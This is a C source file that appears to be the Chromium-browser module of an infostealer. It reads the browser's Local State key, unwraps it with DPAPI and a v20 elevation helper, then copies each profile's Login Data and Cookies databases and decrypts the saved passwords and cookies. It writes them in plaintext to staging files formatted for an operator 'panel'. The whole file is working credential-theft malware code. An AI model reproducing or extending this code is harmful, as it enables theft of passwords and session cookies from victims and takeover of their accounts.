#include "chromium.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <bcrypt.h>
#include <wincrypt.h>

#include "util.h"
#include "v20.h"

#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")

/* ---- minimal winsqlite3 binding ---- */
typedef struct sqlite3 sqlite3;
typedef struct sqlite3_stmt sqlite3_stmt;
typedef int (*sqlite3_open_v2_t)(const char *, sqlite3 **, int, const char *);
typedef int (*sqlite3_prepare_v2_t)(sqlite3 *, const char *, int, sqlite3_stmt **, const char **);
typedef int (*sqlite3_step_t)(sqlite3_stmt *);
typedef const unsigned char *(*sqlite3_column_text_t)(sqlite3_stmt *, int);
typedef const void *(*sqlite3_column_blob_t)(sqlite3_stmt *, int);
typedef int (*sqlite3_column_bytes_t)(sqlite3_stmt *, int);
typedef int (*sqlite3_finalize_t)(sqlite3_stmt *);
typedef int (*sqlite3_close_t)(sqlite3 *);

static struct {
    HMODULE lib;
    sqlite3_open_v2_t open_v2;
    sqlite3_prepare_v2_t prepare;
    sqlite3_step_t step;
    sqlite3_column_text_t col_text;
    sqlite3_column_blob_t col_blob;
    sqlite3_column_bytes_t col_bytes;
    sqlite3_finalize_t finalize;
    sqlite3_close_t close;
} sq;

static int sq_load(void) {
    if (sq.lib) return 1;
    sq.lib = LoadLibraryA("winsqlite3.dll");
    if (!sq.lib) return 0;
    sq.open_v2 = (sqlite3_open_v2_t)GetProcAddress(sq.lib, "sqlite3_open_v2");
    sq.prepare = (sqlite3_prepare_v2_t)GetProcAddress(sq.lib, "sqlite3_prepare_v2");
    sq.step = (sqlite3_step_t)GetProcAddress(sq.lib, "sqlite3_step");
    sq.col_text = (sqlite3_column_text_t)GetProcAddress(sq.lib, "sqlite3_column_text");
    sq.col_blob = (sqlite3_column_blob_t)GetProcAddress(sq.lib, "sqlite3_column_blob");
    sq.col_bytes = (sqlite3_column_bytes_t)GetProcAddress(sq.lib, "sqlite3_column_bytes");
    sq.finalize = (sqlite3_finalize_t)GetProcAddress(sq.lib, "sqlite3_finalize");
    sq.close = (sqlite3_close_t)GetProcAddress(sq.lib, "sqlite3_close");
    return sq.open_v2 && sq.prepare && sq.step && sq.col_text && sq.finalize && sq.close;
}

/* ---- base64 + dpapi ---- */
static int b64_decode(const char *in, unsigned char **out, DWORD *outlen) {
    DWORD n = 0;
    if (!CryptStringToBinaryA(in, 0, CRYPT_STRING_BASE64, NULL, &n, NULL, NULL)) return 0;
    unsigned char *buf = (unsigned char *)malloc(n);
    if (!buf) return 0;
    if (!CryptStringToBinaryA(in, 0, CRYPT_STRING_BASE64, buf, &n, NULL, NULL)) {
        free(buf);
        return 0;
    }
    *out = buf;
    *outlen = n;
    return 1;
}

static int dpapi_unprotect(const unsigned char *in, DWORD inlen, unsigned char **out, DWORD *outlen) {
    DATA_BLOB din = {(DWORD)inlen, (BYTE *)in};
    DATA_BLOB dout = {0, NULL};
    if (!CryptUnprotectData(&din, NULL, NULL, NULL, NULL, 0, &dout)) return 0;
    *out = dout.pbData;
    *outlen = dout.cbData;
    return 1;
}

/* ---- aes-256-gcm ---- */
static int gcm_decrypt(const unsigned char key[32], const unsigned char *nonce, ULONG noncelen,
                       const unsigned char *ct, ULONG ctlen, const unsigned char *tag,
                       ULONG taglen, unsigned char *out) {
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE kh = NULL;
    int ok = 0;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) return 0;
    if (BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) goto done;
    if (BCryptGenerateSymmetricKey(alg, &kh, NULL, 0, (PUCHAR)key, 32, 0) < 0) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    BCRYPT_INIT_AUTH_MODE_INFO(info);
    info.pbNonce = (PUCHAR)nonce;
    info.cbNonce = noncelen;
    info.pbTag = (PUCHAR)tag;
    info.cbTag = taglen;
    ULONG written = 0;
    ok = BCryptDecrypt(kh, (PUCHAR)ct, ctlen, &info, NULL, 0, out, ctlen, &written, 0) >= 0;
done:
    if (kh) BCryptDestroyKey(kh);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static int decrypt_value(const unsigned char key10[32], const unsigned char *key20,
                         const unsigned char *blob, int len, unsigned char *out, int outcap) {
    if (len <= 3 + 12 + 16) return 0;
    const unsigned char *key = NULL;
    if (memcmp(blob, "v10", 3) == 0) key = key10;
    else if (memcmp(blob, "v20", 3) == 0) key = key20;
    if (!key) return 0;
    const unsigned char *nonce = blob + 3;
    const unsigned char *ct = blob + 15;
    int ctlen = len - 15 - 16;
    const unsigned char *tag = blob + len - 16;
    if (ctlen <= 0 || ctlen >= outcap) return 0;
    if (!gcm_decrypt(key, nonce, 12, ct, (ULONG)ctlen, tag, 16, out)) return 0;
    out[ctlen] = 0;
    return ctlen;
}

static int read_local_state_key(const char *user_data, unsigned char key[32]) {
    char path[MAX_PATH];
    snprintf(path, sizeof path, "%s\\Local State", user_data);
    unsigned char *raw = NULL;
    size_t len = 0;
    if (!util_read_file(path, &raw, &len)) return 0;
    raw[len] = 0;

    const char *tag = "\"encrypted_key\"";
    char *p = strstr((char *)raw, tag);
    if (!p) { free(raw); return 0; }
    p = strchr(p + strlen(tag), ':');
    if (!p) { free(raw); return 0; }
    ++p;
    while (*p == ' ' || *p == '\t') ++p;
    if (*p != '"') { free(raw); return 0; }
    ++p;
    char *end = strchr(p, '"');
    if (!end) { free(raw); return 0; }
    *end = 0;

    unsigned char *blob = NULL;
    DWORD bloblen = 0;
    int ok = 0;
    if (b64_decode(p, &blob, &bloblen) && bloblen > 5 && memcmp(blob, "DPAPI", 5) == 0) {
        unsigned char *plain = NULL;
        DWORD plainlen = 0;
        if (dpapi_unprotect(blob + 5, bloblen - 5, &plain, &plainlen) && plainlen >= 32) {
            memcpy(key, plain, 32);
            ok = 1;
        }
        if (plain) LocalFree(plain);
    }
    free(blob);
    free(raw);
    return ok;
}

static void append_line(const char *path, const char *line) {
    FILE *f = fopen(path, "ab");
    if (!f) return;
    fputs(line, f);
    fputc('\n', f);
    fclose(f);
}

static char *json_escape(const char *s) {
    return (char *)s; /* the panel splits on | and trims, no json involved */
}

static int dump_profile(const char *profile, const unsigned char key[32],
                        const unsigned char *key20, const char *staging) {
    int rows = 0;
    char db[MAX_PATH], tmp[MAX_PATH], line[2048];
    snprintf(db, sizeof db, "%s\\Login Data", profile);
    if (util_exists(db)) {
        snprintf(tmp, sizeof tmp, "%s\\login_tmp.db", staging);
        if (util_copy_file(db, tmp)) {
            sqlite3 *con = NULL;
            if (sq.open_v2(tmp, &con, 0x00000002, NULL) == 0) { /* READONLY */
                sqlite3_stmt *st = NULL;
                if (sq.prepare(con, "SELECT origin_url, username_value, password_value FROM logins", -1, &st, NULL) == 0) {
                    char outpath[MAX_PATH];
                    snprintf(outpath, sizeof outpath, "%s\\passwords.txt", staging);
                    while (sq.step(st) == 100) { /* SQLITE_ROW */
                        const char *url = (const char *)sq.col_text(st, 0);
                        const char *login = (const char *)sq.col_text(st, 1);
                        const void *pw = sq.col_blob(st, 2);
                        int pwlen = sq.col_bytes(st, 2);
                        unsigned char plain[1024];
                        int n = 0;
                        if (pw && pwlen) n = decrypt_value(key, key20, (const unsigned char *)pw, pwlen, plain, sizeof plain);
                        if (!url) url = "";
                        if (!login) login = "";
                        snprintf(line, sizeof line, "%s|%s|%s", url, login, n > 0 ? (char *)plain : "");
                        append_line(outpath, line);
                        rows++;
                    }
                    sq.finalize(st);
                }
                sq.close(con);
            }
            DeleteFileA(tmp);
        }
    }

    snprintf(db, sizeof db, "%s\\Network\\Cookies", profile);
    if (!util_exists(db)) snprintf(db, sizeof db, "%s\\Cookies", profile);
    if (util_exists(db)) {
        snprintf(tmp, sizeof tmp, "%s\\cookie_tmp.db", staging);
        if (util_copy_file(db, tmp)) {
            sqlite3 *con = NULL;
            if (sq.open_v2(tmp, &con, 0x00000002, NULL) == 0) {
                sqlite3_stmt *st = NULL;
                if (sq.prepare(con, "SELECT host_key, name, value, encrypted_value FROM cookies", -1, &st, NULL) == 0) {
                    char outpath[MAX_PATH];
                    snprintf(outpath, sizeof outpath, "%s\\cookies.txt", staging);
                    while (sq.step(st) == 100) {
                        const char *host = (const char *)sq.col_text(st, 0);
                        const char *name = (const char *)sq.col_text(st, 1);
                        const char *val = (const char *)sq.col_text(st, 2);
                        const void *enc = sq.col_blob(st, 3);
                        int enclen = sq.col_bytes(st, 3);
                        unsigned char plain[4096];
                        int n = 0;
                        if ((!val || !val[0]) && enc && enclen)
                            n = decrypt_value(key, key20, (const unsigned char *)enc, enclen, plain, sizeof plain);
                        if (!host) host = "";
                        if (!name) name = "";
                        snprintf(line, sizeof line, "%s|%s|%s", host, name,
                                 n > 0 ? (char *)plain : (val ? val : ""));
                        append_line(outpath, line);
                        rows++;
                    }
                    sq.finalize(st);
                }
                sq.close(con);
            }
            DeleteFileA(tmp);
        }
    }
    return rows;
}

void chromium_begin(const char *staging) {
    char path[MAX_PATH];
    snprintf(path, sizeof path, "%s\\passwords.txt", staging);
    DeleteFileA(path);
    snprintf(path, sizeof path, "%s\\cookies.txt", staging);
    DeleteFileA(path);
}

int chromium_dump(const char *user_data, const char *staging) {
    if (!sq_load()) return 0;
    unsigned char key[32];
    if (!read_local_state_key(user_data, key)) return 0;

    /* v20 key needs elevation; computed once per profile root and cached */
    static char cached_root[MAX_PATH];
    static unsigned char cached_v20[32];
    static int cached_v20_ok;
    char state_path[MAX_PATH];
    snprintf(state_path, sizeof state_path, "%s\\Local State", user_data);
    unsigned char v20key[32];
    int have20 = 0;
    if (cached_v20_ok && _stricmp(cached_root, user_data) == 0) {
        memcpy(v20key, cached_v20, 32);
        have20 = 1;
    } else if (v20_master_key(state_path, v20key)) {
        memcpy(cached_v20, v20key, 32);
        snprintf(cached_root, sizeof cached_root, "%s", user_data);
        cached_v20_ok = 1;
        have20 = 1;
    }

    int total = 0;
    char pattern[MAX_PATH];
    snprintf(pattern, sizeof pattern, "%s\\*", user_data);
    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return 0;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0) continue;
        if (_stricmp(fd.cFileName, "Default") != 0 && _strnicmp(fd.cFileName, "Profile", 7) != 0) continue;
        char profile[MAX_PATH];
        snprintf(profile, sizeof profile, "%s\\%s", user_data, fd.cFileName);
        total += dump_profile(profile, key, have20 ? v20key : NULL, staging);
    } while (FindNextFileA(h, &fd));
    FindClose(h);
    return total;
}
